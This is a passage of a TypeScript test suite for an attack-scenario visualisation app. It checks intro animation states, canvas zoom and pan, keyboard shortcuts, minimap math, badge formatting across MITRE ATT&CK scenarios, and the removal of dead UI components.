    assert.equal(clampIntroProgress(-12), 0);
    assert.equal(clampIntroProgress(42.4), 42);
    assert.equal(clampIntroProgress(145), 100);
    assert.equal(formatIntroProgressPct(0), '00%');
    assert.equal(formatIntroProgressPct(7), '07%');
    assert.equal(formatIntroProgressPct(100), '100%');

    // 2. 4-Phase sequence progression
    assert.equal(resolveIntroPhase(0).id, 'INK_SYNTHESIS');
    assert.equal(resolveIntroPhase(35).id, 'VECTOR_THRUST');
    assert.equal(resolveIntroPhase(72).id, 'TELEMETRY_SYNC');
    assert.equal(resolveIntroPhase(98).id, 'READY_BURST');

    // 3. Choreographed anime emblem states & subsystem readiness
    const s0 = computeIntroSequenceState(0);
    assert.equal(s0.mechaWingsDeployed, false);
    assert.equal(s0.spearheadSlashed, false);
    assert.equal(s0.hikariFlareActive, false);
    assert.equal(s0.wordmarkLocked, false);
    assert.equal(s0.isComplete, false);
    assert.ok(s0.modules.every((m) => !m.isReady));

    const s55 = computeIntroSequenceState(55);
    assert.equal(s55.mechaWingsDeployed, true);
    assert.equal(s55.spearheadSlashed, true);
    assert.equal(s55.hikariFlareActive, true);
    assert.equal(s55.wordmarkLocked, false);
    assert.equal(s55.modules[0].isReady, true);
    assert.equal(s55.modules[1].isReady, true);
    assert.equal(s55.modules[2].isReady, false);

    const s100 = computeIntroSequenceState(100);
    assert.equal(s100.isComplete, true);
    assert.equal(s100.wordmarkLocked, true);
    assert.ok(s100.modules.every((m) => m.isReady));

    // 4. ?autostart=1 and ?skipIntro=1 query parameter detection
    assert.equal(shouldSkipIntroFromSearch(''), false);
    assert.equal(shouldSkipIntroFromSearch('?foo=bar'), false);
    assert.equal(shouldSkipIntroFromSearch('?autostart=1'), true);
    assert.equal(shouldSkipIntroFromSearch('?skipIntro=true'), true);
  });

  it('computeScrollWheelZoom zooms gradually (~5% per notch) and never jumps directly to min/max bounds on a single wheel event', async () => {
    const {
      computeScrollWheelZoom,
      MIN_CANVAS_ZOOM,
      MAX_CANVAS_ZOOM,
    } = await import('./canvas-interaction-engine');

    // Single wheel down (zoom out) from 1.00 -> ~0.95 (never 0.45)
    const zoomOutOneStep = computeScrollWheelZoom(1, 100);
    assert.equal(zoomOutOneStep, 0.95);
    assert.ok(zoomOutOneStep > MIN_CANVAS_ZOOM);

    // Single wheel up (zoom in) from 1.00 -> ~1.052 (never 2.50)
    const zoomInOneStep = computeScrollWheelZoom(1, -100);
    assert.equal(zoomInOneStep, 1.052);
    assert.ok(zoomInOneStep < MAX_CANVAS_ZOOM);

    // Even an extreme deltaY spike (e.g. 1200) is clamped to a gentle step
    const extremeSpikeOut = computeScrollWheelZoom(1, 1200);
    assert.equal(extremeSpikeOut, 0.95);
  });

  it('keyboard-shortcuts catalog and hotkey resolver map B to Box Select, P to Pan/Pen, and canvas navigation keys accurately', async () => {
    const {
      KEYBOARD_SHORTCUT_ITEMS,
      SHORTCUT_CATEGORIES,
      filterKeyboardShortcuts,
      isEditableKeyboardTarget,
      resolveKeyboardShortcutCommand,
      KEYBOARD_PAN_STEP_PX,
    } = await import('./keyboard-shortcuts');

    assert.equal(SHORTCUT_CATEGORIES.length, 4);
    assert.ok(KEYBOARD_SHORTCUT_ITEMS.length >= 16);
    assert.equal(KEYBOARD_PAN_STEP_PX, 48);

    // 1. Verify B -> Box Select and P -> Pan Page / Pen
    assert.equal(resolveKeyboardShortcutCommand({ key: 'b' }), 'TOOL_BOX_SELECT');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'B' }), 'TOOL_BOX_SELECT');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'p' }), 'TOOL_PAN_PAGE');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'P' }), 'TOOL_PAN_PAGE');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'h' }), 'TOOL_PAN_PAGE');

    // 2. Verify Zoom, Reset, and Directional Panning
    assert.equal(resolveKeyboardShortcutCommand({ key: '+' }), 'ZOOM_IN');
    assert.equal(resolveKeyboardShortcutCommand({ key: '=' }), 'ZOOM_IN');
    assert.equal(resolveKeyboardShortcutCommand({ key: '-' }), 'ZOOM_OUT');
    assert.equal(resolveKeyboardShortcutCommand({ key: '0' }), 'RESET_CANVAS');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'r' }), 'RESET_CANVAS');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'ArrowUp' }), 'PAN_UP');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'ArrowDown' }), 'PAN_DOWN');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'ArrowLeft' }), 'PAN_LEFT');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'ArrowRight' }), 'PAN_RIGHT');

    // 3. Verify Toggles & Help Overlay
    assert.equal(resolveKeyboardShortcutCommand({ key: 'c' }), 'TOGGLE_AUTOCAM');
    assert.equal(resolveKeyboardShortcutCommand({ key: 't' }), 'TOGGLE_TACTICAL');
    assert.equal(
      resolveKeyboardShortcutCommand({ key: '?' }),
      'TOGGLE_SHORTCUTS_HELP'
    );
    assert.equal(
      resolveKeyboardShortcutCommand({ key: 'a', ctrlKey: true }),
      'SELECT_ALL_NODES'
    );
    assert.equal(resolveKeyboardShortcutCommand({ key: 'Escape' }), 'ESCAPE');

    // 4. Ignore single-key hotkeys when typing in INPUT or TEXTAREA
    assert.equal(isEditableKeyboardTarget('INPUT', false), true);
    assert.equal(isEditableKeyboardTarget('TEXTAREA', false), true);
    assert.equal(isEditableKeyboardTarget('DIV', false), false);
    assert.equal(
      resolveKeyboardShortcutCommand({ key: 'b', targetTagName: 'INPUT' }),
      null
    );

    // 5. Filtering by category and search query
    const toolShortcuts = filterKeyboardShortcuts('', 'TOOLS_SELECTION');
    assert.ok(toolShortcuts.some((s) => s.id === 'TOOL_BOX_SELECT'));
    assert.ok(toolShortcuts.some((s) => s.id === 'TOOL_PAN_PAGE'));

    const boxSearch = filterKeyboardShortcuts('Box Select', 'ALL');
    assert.ok(boxSearch.length >= 1);
    assert.equal(boxSearch[0].id, 'TOOL_BOX_SELECT');
    assert.equal(resolveKeyboardShortcutCommand({ key: 'm' }), null);
  });

  it('computeMinimapViewportRect, computePanFromMinimapPoint, and Zero-Truncation UI standards work accurately and forbid ellipsis in active UI components', async () => {
    const {
      computeMinimapViewportRect,
      computePanFromMinimapPoint,
    } = await import('./canvas-interaction-engine');
    const {
      formatConciseInternalFlowPill,
      ZERO_TRUNCATION_STANDARD,
    } = await import('./ui-text-standards');
    const fs = await import('node:fs');
    const path = await import('node:path');

    // 1. Minimap viewport rectangle math at 1x and zoomed/panned states
    const rect1x = computeMinimapViewportRect({
      panX: 0,
      panY: 0,
      zoomScale: 1,
    });
    assert.equal(rect1x.x, 0);
    assert.equal(rect1x.y, 0);
    assert.equal(rect1x.width, 1480);
    assert.equal(rect1x.height, 650);

    const rect2x = computeMinimapViewportRect({
      panX: -200,
      panY: -100,
      zoomScale: 2,
      containerWidth: 1000,
      containerHeight: 500,
    });
    assert.ok(rect2x.width < 1480);
    assert.ok(rect2x.height < 650);
    assert.ok(rect2x.x > 0);
    assert.ok(rect2x.y > 0);

    // 2. Minimap click-to-pan centers the clicked whiteboard coordinate
    const centerPan = computePanFromMinimapPoint({
      targetWx: 740,
      targetWy: 325,
      zoomScale: 1,
      containerWidth: 1000,
      containerHeight: 500,
    });
    assert.equal(centerPan.x, 0);
    assert.equal(centerPan.y, 0);

    const topLeftPan = computePanFromMinimapPoint({
      targetWx: 0,
      targetWy: 0,
      zoomScale: 1,
      containerWidth: 1000,
      containerHeight: 500,
    });
    assert.equal(topLeftPan.x, 500);
    assert.equal(topLeftPan.y, 250);

    // 3. Concise internal flow pills never contain '...'
    assert.equal(ZERO_TRUNCATION_STANDARD.forbidEllipsisOnCardsAndPills, true);

    const flowPill = formatConciseInternalFlowPill({
      sequenceCode: '1.1',
      forwardSeq: '1.1',
      returnSeq: '1.1',
      label: 'Dispatch Request to Engine',
      returnLabel: 'RESP SESSION_OPEN',
    });
    assert.equal(flowPill.codeBadge, '#1.1');
    assert.equal(flowPill.shortRoute, '(1.1→ · ⇠1.1)');
    assert.equal(flowPill.shortRoute.includes('...'), false);
    assert.ok(flowPill.tooltipDetail.includes('Dispatch Request to Engine'));

    // 4. Permanent Zero-Truncation guard on active UI components
    const { readInspectorSources } = await import('./read-inspector-sources');
    const { readStepGuideSources } = await import('./read-step-guide-sources');
    const { readInspectorMiniMapSources } = await import(
      './read-inspector-minimap-sources'
    );
    const zeroTruncateFiles = [
      'components/AttackSidebar.tsx',
      'components/AttackVisualizer.tsx',
      'components/DraggableDiagramNode.tsx',
      'components/PlaybackControlBar.tsx',
      'components/ThreatIntelCard.tsx',
      'components/canvas/ProcessMemoryView.tsx',
      'components/canvas/RawTablesView.tsx',
    ];
    for (const relPath of zeroTruncateFiles) {
      const fullPath = path.join(process.cwd(), relPath);
      const source = fs.readFileSync(fullPath, 'utf8');
      assert.equal(
        /\btruncate\b/.test(source),
        false,
        `${relPath} must not contain CSS 'truncate' class (violates Zero-Truncation Standard)`
      );
    }
    assert.equal(
      /\btruncate\b/.test(readInspectorSources()),
      false,
      'components/inspector/* must not contain CSS truncate class (violates Zero-Truncation Standard)'
    );
    assert.equal(
      /\btruncate\b/.test(readStepGuideSources()),
      false,
      'components/step-guide/* must not contain CSS truncate class (violates Zero-Truncation Standard)'
    );
    assert.equal(
      /\btruncate\b/.test(readInspectorMiniMapSources()),
      false,
      'components/inspector-minimap/* must not contain CSS truncate class (violates Zero-Truncation Standard)'
    );
  });

  it('filterAttackVectorLibrary and instantiateAttackVectorNode support side-panel search and drag-and-drop vector injection into the simulation canvas', async () => {
    const {
      filterAttackVectorLibrary,
      instantiateAttackVectorNode,
      PREDEFINED_ATTACK_VECTOR_LIBRARY,
      computeForceDirectedNodeLayout,
      searchAttackGraphNodes,
    } = await import('./canvas-interaction-engine');

    // 1. Pre-defined attack vector library contains 10 MITRE ATT&CK vectors across 4 tactic categories
    assert.equal(PREDEFINED_ATTACK_VECTOR_LIBRARY.length, 10);

    const krbResults = filterAttackVectorLibrary('T1558.003', 'ALL');
    assert.equal(krbResults.length, 1);
    assert.equal(krbResults[0].id, 'vec-kerberoasting-tgs');

    const lateralResults = filterAttackVectorLibrary('', 'CREDENTIAL_LATERAL');
    assert.ok(lateralResults.length >= 3);

    // 2. Instantiating a dropped attack vector creates a connected WhiteboardSketchNode and WhiteboardSketchFlow
    const baseSchematic = buildWhiteboardSchematic(ATTACK_SCENARIOS[0], 1);
    const { node, flow } = instantiateAttackVectorNode({
      template: krbResults[0],
      existingNodes: baseSchematic.nodes,
      dropWx: 980,
      dropWy: 280,
      activeStageIndex: 1,
      sequenceOffset: 1,
    });

    assert.equal(node.wx, 980);
    assert.equal(node.wy, 280);
    assert.ok(node.label.includes('Kerberoasting'));
    assert.ok(flow);
    assert.equal(flow.toNodeId, node.id);
    assert.ok(flow.pathD.startsWith('M '));

    // 3. Injected node is searchable via top toolbar search and organized by Force-Directed Auto-Layout
    const combinedNodes = [...baseSchematic.nodes, node];
    const combinedFlows = [...baseSchematic.flows, flow];
    const searchRes = searchAttackGraphNodes(combinedNodes, 'T1558.003');
    assert.equal(searchRes.isFiltering, true);
    assert.ok(searchRes.matchedNodeIds.includes(node.id));

    const layoutRes = computeForceDirectedNodeLayout({
      nodes: combinedNodes,
      flows: combinedFlows,
      zones: baseSchematic.zones,
      mode: 'BALANCED',
    });
    assert.ok(layoutRes.nodeOffsets[node.id]);
  });

  it('enforces single-line, two-way arrowhead, number-only communication links across all 85 scenarios and internal sub-boards', async () => {
    const fs = await import('node:fs');
    const path = await import('node:path');
    const svgSource = fs.readFileSync(
      path.join(process.cwd(), 'components/canvas/SketchWhiteboardSvg.tsx'),
      'utf8'
    );

    // 1. SketchWhiteboardSvg must NOT render dual return paths or text badges on links
    assert.equal(
      svgSource.includes('flow.returnPathD'),
      false,
      'SketchWhiteboardSvg must not render a second return line (flow.returnPathD)'
    );
    assert.equal(
      svgSource.includes('flow-forward-badge-'),
      false,
      'SketchWhiteboardSvg must not render text labels (flow-forward-badge-) on links'
    );
    assert.equal(
      svgSource.includes('flow-return-badge-'),
      false,
      'SketchWhiteboardSvg must not render return text labels (flow-return-badge-) on links'
    );
    assert.equal(
      svgSource.includes('backbone-badge-'),
      false,
      'SketchWhiteboardSvg must not render backbone text pills on the canvas'
    );

    // 2. SketchWhiteboardSvg MUST render forward-only directed arrowheads (markerEnd + forward-arrow-tip, NO markerStart / backward-arrow-tip),
    //    lock the traveling sphere strictly to keyPoints="0;1" along flow.pathD, and display a number-only badge
    assert.equal(
      svgSource.includes('markerStart='),
      false,
      'Directed communication line must NOT include markerStart (backward arrowhead)'
    );
    assert.equal(
      svgSource.includes('backward-arrow-tip-'),
      false,
      'Directed communication line must NOT include backward-arrow-tip at start'
    );
    assert.equal(
      svgSource.includes('markerEnd='),
      true,
      'Directed communication line must include markerEnd at destination'
    );
    assert.equal(
      svgSource.includes('forward-arrow-tip-'),
      true,
      'Directed communication line must include forward-arrow-tip at destination'
    );
    assert.equal(
      svgSource.includes('keyPoints="0;1"'),
      true,
      'Traveling sphere animateMotion must lock keyPoints="0;1" to move strictly in arrow direction'
    );
    assert.equal(
      svgSource.includes('flow-step-circle-'),
      true,
      'Single communication line must include number-only badge (flow-step-circle-)'
    );

    // 3. Verify across all scenarios & all 3 environments that every communication link has:
    //    - 1 directed link per stage, no duplicate node pairs, numeric-only badge
    //    - positive dot product between raw node direction, trimmed path direction, and end arrowhead tangent (sphere ALWAYS moves into the arrowhead!)
    const environments: ActiveEnvironmentId[] = ['WORKSTATION', 'SERVER', 'CLOUD'];
    for (const scenario of ATTACK_SCENARIOS) {
      for (const env of environments) {
        const schematic = buildWhiteboardSchematic(scenario, 0, env);
        assert.equal(
          schematic.flows.length,
          scenario.stages.length,
          `${scenario.id} (${env}) must have 1 communication link per stage`
        );
        const nodeById = new Map(schematic.nodes.map((n) => [n.id, n]));
        const seenPairs = new Set<string>();
        for (const flow of schematic.flows) {
          const pairKey = [flow.fromNodeId, flow.toNodeId].sort().join('<->');
          assert.equal(
            seenPairs.has(pairKey),
            false,
            `${scenario.id} (${env}) must have only 1 line between ${pairKey}`
          );
          seenPairs.add(pairKey);
          assert.ok(flow.stepNo >= 1, `${scenario.id} flow must have valid stepNo`);
          assert.ok(
            /^\d+(\.\d+)*$/.test(flow.sequenceCode || String(flow.stepNo)),
            `${scenario.id} flow badge must be numeric only (got ${flow.sequenceCode})`
          );
          assert.ok(flow.pathD.startsWith('M '), `${scenario.id} flow must have valid SVG pathD`);

          const fromNode = nodeById.get(flow.fromNodeId);
          const toNode = nodeById.get(flow.toNodeId);
          assert.ok(fromNode && toNode, `${scenario.id} flow endpoints must resolve to nodes`);

          // Raw direction (fromNode -> toNode) vs trimmed sphere travel vector (fromX,fromY -> toX,toY)
          const rawDx = toNode.wx - fromNode.wx;
          const rawDy = toNode.wy - fromNode.wy;
          const travelDx = flow.toX - flow.fromX;
          const travelDy = flow.toY - flow.fromY;
          const travelDotRaw = rawDx * travelDx + rawDy * travelDy;
          assert.ok(
            travelDotRaw > 0,
            `${scenario.id} (${env}) step ${flow.stepNo}: trimmed sphere path flipped opposite to node direction`
          );

          // Forward arrowhead tangent at t=0.99 must align positively with sphere motion direction
          const endTip = flow.forwardArrows[flow.forwardArrows.length - 1];
          assert.ok(endTip, `${scenario.id} flow must include end forwardArrow tip`);
          const tipRad = (endTip.angleDeg * Math.PI) / 180;
          const tipCos = Math.cos(tipRad);
          const tipSin = Math.sin(tipRad);
          const lastSegDx =
            flow.xKeyframes[flow.xKeyframes.length - 1] -
            flow.xKeyframes[flow.xKeyframes.length - 2];
          const lastSegDy =
            flow.yKeyframes[flow.yKeyframes.length - 1] -
            flow.yKeyframes[flow.yKeyframes.length - 2];
          const tipDotMotion = tipCos * lastSegDx + tipSin * lastSegDy;
          assert.ok(
            tipDotMotion > 0,
            `${scenario.id} (${env}) step ${flow.stepNo}: forward arrowhead angle (${endTip.angleDeg}°) does not match sphere travel vector`
          );
        }
      }
    }
  });

  it('merges the colored role badge and white node card into a single concise colored analytical badge across all 85 scenarios, all 3 environments, and internal sub-boards', async () => {
    const fs = await import('node:fs');
    const path = await import('node:path');
    const { formatMergedDiagramNodeBadge } = await import('./ui-text-standards');

    const nodeCompSource = fs.readFileSync(
      path.join(process.cwd(), 'components/DraggableDiagramNode.tsx'),
      'utf8'
    );

    // 1. DraggableDiagramNode must render the single merged colored badge (node-merged-badge-) and no separate white card (min-w-[172px])
    assert.equal(
      nodeCompSource.includes('node-merged-badge-'),
      true,
      'DraggableDiagramNode must render the merged colored badge'
    );
    assert.equal(
      nodeCompSource.includes('min-w-[172px]'),
      false,
      'DraggableDiagramNode must not render the old separate white card below the icon'
    );

    // 2. Verify across all 85 scenarios and all 3 environments that every node produces a concise, non-truncated merged badge
    const envs = ['WORKSTATION', 'SERVER', 'CLOUD'] as const;
    for (const scenario of ATTACK_SCENARIOS) {
      for (const env of envs) {
        const schematic = buildWhiteboardSchematic(scenario, 0, env);
        for (const node of schematic.nodes) {
          const merged = formatMergedDiagramNodeBadge(node, false);
          assert.ok(merged.seqBadge.length >= 1);
          assert.ok(
            merged.shortTitle.length > 0 && merged.shortTitle.length <= 32,
            `${scenario.id} [${env}] node ${node.id} shortTitle "${merged.shortTitle}" must be concise`
          );
          assert.ok(
            merged.keyMetric.length > 0 && merged.keyMetric.length <= 28,
            `${scenario.id} [${env}] node ${node.id} keyMetric "${merged.keyMetric}" must be concise`
          );
          assert.equal(
            merged.combinedSingleLine.includes('...'),
            false,
            `${scenario.id} [${env}] merged badge must never contain ellipsis`
          );
        }
      }

      // Also verify internal sub-board nodes
      const mainBoard = buildWhiteboardSchematic(scenario, 1, 'WORKSTATION');
      const subBoard = buildInternalNodeSubBoard(
        scenario,
        mainBoard.nodes[2],
        mainBoard.flows,
        1
      );
      for (const subNode of subBoard.subNodes) {
        const mergedSub = formatMergedDiagramNodeBadge(subNode, true);
        assert.ok(
          mergedSub.seqBadge.startsWith('#3.'),
          `Internal sub-node seqBadge must start with #3. (got ${mergedSub.seqBadge})`
        );
        assert.ok(mergedSub.shortTitle.length > 0 && mergedSub.shortTitle.length <= 32);
        assert.ok(mergedSub.keyMetric.length > 0 && mergedSub.keyMetric.length <= 28);
      }
    }
  });

  it('completely removes Bottom Telemetry Stream (TelemetryFlowPanel) and all associated dead code', async () => {
    const fs = await import('node:fs');
    const path = await import('node:path');

    // 1. TelemetryFlowPanel.tsx must be deleted
    assert.equal(
      fs.existsSync(path.join(process.cwd(), 'components/TelemetryFlowPanel.tsx')),
      false,
      'components/TelemetryFlowPanel.tsx must be deleted'
    );

    // 2. Workbench, Header, and SettingsDrawer must contain zero dead references to Bottom Telemetry Stream
    const filesToCheck = [
      'components/AttackExplorerWorkbench.tsx',
      'components/AttackHeader.tsx',
      'components/SettingsDrawer.tsx',
    ];
    const forbiddenDeadTokens = [
      'TelemetryFlowPanel',
      'DEFAULT_TELEMETRY_HEIGHT',
      'telemetryOpen',
      'onToggleTelemetry',
      'telemetryHeight',
      'setTelemetryHeight',
      'toggle-bottom-telemetry-btn',
      'Bottom Telemetry Stream',
    ];

    for (const relPath of filesToCheck) {
      const content = fs.readFileSync(path.join(process.cwd(), relPath), 'utf8');
      for (const token of forbiddenDeadTokens) {
        assert.equal(
          content.includes(token),
          false,
          `${relPath} must not contain dead code reference "${token}"`
        );
      }
    }
  });

  it('removes AttackStepProgressBar, DiagramLegendPanel, dead files, header Auto-Layout, and top environment/topology bar while merging canvas interaction tools into the default-hidden compact floating PlaybackControlBar', async () => {
    const fs = await import('node:fs');
    const path = await import('node:path');

    // 1. Deleted dead files must not exist
    const deletedFiles = [
      'components/AttackStepProgressBar.tsx',
      'components/DiagramLegendPanel.tsx',
      'components/EntityDrillDownDrawer.tsx',
      'components/IsometricNodeIcons.tsx',
      'components/MitreStats.tsx',
      'components/canvas/SequenceView.tsx',
      'hooks/use-mobile.ts',
      'lib/active-environment-context.tsx',
      'lib/attack-visualizer-geometry.ts',
      'lib/camera-choreography.ts',
    ];
    for (const rel of deletedFiles) {
      assert.equal(
        fs.existsSync(path.join(process.cwd(), rel)),
        false,
        `${rel} must be deleted`
      );
    }

    // 2. AttackExplorerWorkbench, AttackHeader, SettingsDrawer, and AttackVisualizer must not contain AttackStepProgressBar, DiagramLegendPanel, or top-toolbar-auto-layout-btn
    const workbenchSrc = fs.readFileSync(
      path.join(process.cwd(), 'components/AttackExplorerWorkbench.tsx'),
      'utf8'
    );
    assert.equal(workbenchSrc.includes('AttackStepProgressBar'), false);
    assert.equal(workbenchSrc.includes('showLegend'), false);
    assert.equal(workbenchSrc.includes('handleTriggerAutoLayout'), false);

    const headerSrc = fs.readFileSync(
      path.join(process.cwd(), 'components/AttackHeader.tsx'),
      'utf8'
    );
    assert.equal(headerSrc.includes('top-toolbar-auto-layout-btn'), false);
    assert.equal(headerSrc.includes('nav-operational-guide-btn'), false);
    assert.equal(headerSrc.includes('showLegend'), false);

    const settingsSrc = fs.readFileSync(
      path.join(process.cwd(), 'components/SettingsDrawer.tsx'),
      'utf8'
    );
    assert.equal(settingsSrc.includes('settings-legend-toggle-btn'), false);
    assert.equal(settingsSrc.includes('showLegend'), false);

    const visualizerSrc = fs.readFileSync(
      path.join(process.cwd(), 'components/AttackVisualizer.tsx'),
      'utf8'
    );
    assert.equal(visualizerSrc.includes('current-environment-context-bar'), false);
    assert.equal(visualizerSrc.includes('canvas-active-environment-pill'), false);
    assert.equal(visualizerSrc.includes('TOPOLOGY ('), false);
    assert.equal(visualizerSrc.includes('DiagramLegendPanel'), false);
    assert.equal(visualizerSrc.includes('showLegend'), false);

    // 3. PlaybackControlBar must default to hidden (defaultHidden = true) and host the merged compact canvas interaction tools
    const controlBarSrc = fs.readFileSync(
      path.join(process.cwd(), 'components/PlaybackControlBar.tsx'),
      'utf8'
    );
    assert.equal(controlBarSrc.includes('defaultHidden = true'), true);
    assert.equal(controlBarSrc.includes('useState(defaultHidden)'), true);
    assert.equal(controlBarSrc.includes('canvas-interaction-toolbar'), true);
    assert.equal(controlBarSrc.includes('canvas-mode-select-btn'), true);
    assert.equal(controlBarSrc.includes('canvas-mode-pan-btn'), true);
    assert.equal(controlBarSrc.includes('canvas-auto-layout-btn'), true);
    assert.equal(controlBarSrc.includes('canvas-select-all-btn'), true);
    assert.equal(controlBarSrc.includes('canvas-toggle-diagram-tooltips-btn'), true);
    assert.equal(controlBarSrc.includes('canvas-shortcuts-btn'), false);
    assert.equal(controlBarSrc.includes('canvas-reset-layout-btn'), true);
  });

  it('completely removes Scroll Walkthrough (scrollytelling) and all associated dead code', async () => {
    const fs = await import('node:fs');
    const path = await import('node:path');

    const deletedFiles = [
      'components/ProcessHollowingScrollytellingView.tsx',
      'components/NotebookLmInteractiveShapeCanvas.tsx',
      'components/PhPptFilmCanvas.tsx',
      'components/ProcessHollowingPresentationView.tsx',
      'lib/process-hollowing-scrollytelling.ts',
      'lib/process-hollowing-scrollytelling.test.ts',
      'lib/universal-scrollytelling.ts',
      'lib/universal-scrollytelling.test.ts',
      'lib/process-hollowing-presentation.ts',
      'lib/process-hollowing-presentation.test.ts',
      'lib/process-hollowing-film-timeline.ts',
      'lib/process-hollowing-film-timeline.test.ts',
      'docs/process-hollowing-cinematic-motion-spec.md',
      'docs/storyboards/process-hollowing-ppt.md',
      'docs/storyboards/animation-catalog.md',
    ];
    for (const rel of deletedFiles) {
      assert.equal(
        fs.existsSync(path.join(process.cwd(), rel)),
        false,
        `${rel} must be deleted`
      );
    }

    const { readInspectorSources } = await import('./read-inspector-sources');
    const { readStepGuideSources } = await import('./read-step-guide-sources');
    const { readInspectorMiniMapSources } = await import(
      './read-inspector-minimap-sources'
    );
    const filesToCheck = [
      'components/AttackExplorerWorkbench.tsx',
      'components/AttackHeader.tsx',
      'components/DiagramCanvas.tsx',
      'components/SettingsDrawer.tsx',
      'lib/diagram-memory-store.ts',
      'app/scenarios/[id]/page.tsx',
    ];
    const forbiddenDeadTokens = [
      'SCROLLYTELLING',
      'Scroll Walkthrough',
      'ProcessHollowingScrollytellingView',
      'ProcessHollowingSyncedSubStepsList',
      'NotebookLmInteractiveShapeCanvas',
      'universal-scrollytelling',
      'process-hollowing-scrollytelling',
      'data-scrolly-stage',
      'data-scrolly-clause',
      'launch-scroll-walkthrough-banner',
      'PhPptFilmCanvas',
      'ProcessHollowingPresentationView',
    ];

    for (const relPath of filesToCheck) {
      const content = fs.readFileSync(path.join(process.cwd(), relPath), 'utf8');
      for (const token of forbiddenDeadTokens) {
        assert.equal(
          content.includes(token),
          false,
          `${relPath} must not contain dead code reference "${token}"`
        );
      }
    }

    const inspectorBundle = readInspectorSources();
    for (const token of forbiddenDeadTokens) {
      assert.equal(
        inspectorBundle.includes(token),
        false,
        `components/inspector/* must not contain dead code reference "${token}"`
      );
    }

    const stepGuideBundle = readStepGuideSources();
    for (const token of forbiddenDeadTokens) {
      assert.equal(
        stepGuideBundle.includes(token),
        false,
        `components/step-guide/* must not contain dead code reference "${token}"`
      );
    }

    const miniMapBundle = readInspectorMiniMapSources();
    for (const token of forbiddenDeadTokens) {
      assert.equal(
        miniMapBundle.includes(token),
        false,
        `components/inspector-minimap/* must not contain dead code reference "${token}"`
      );
    }
  });
});



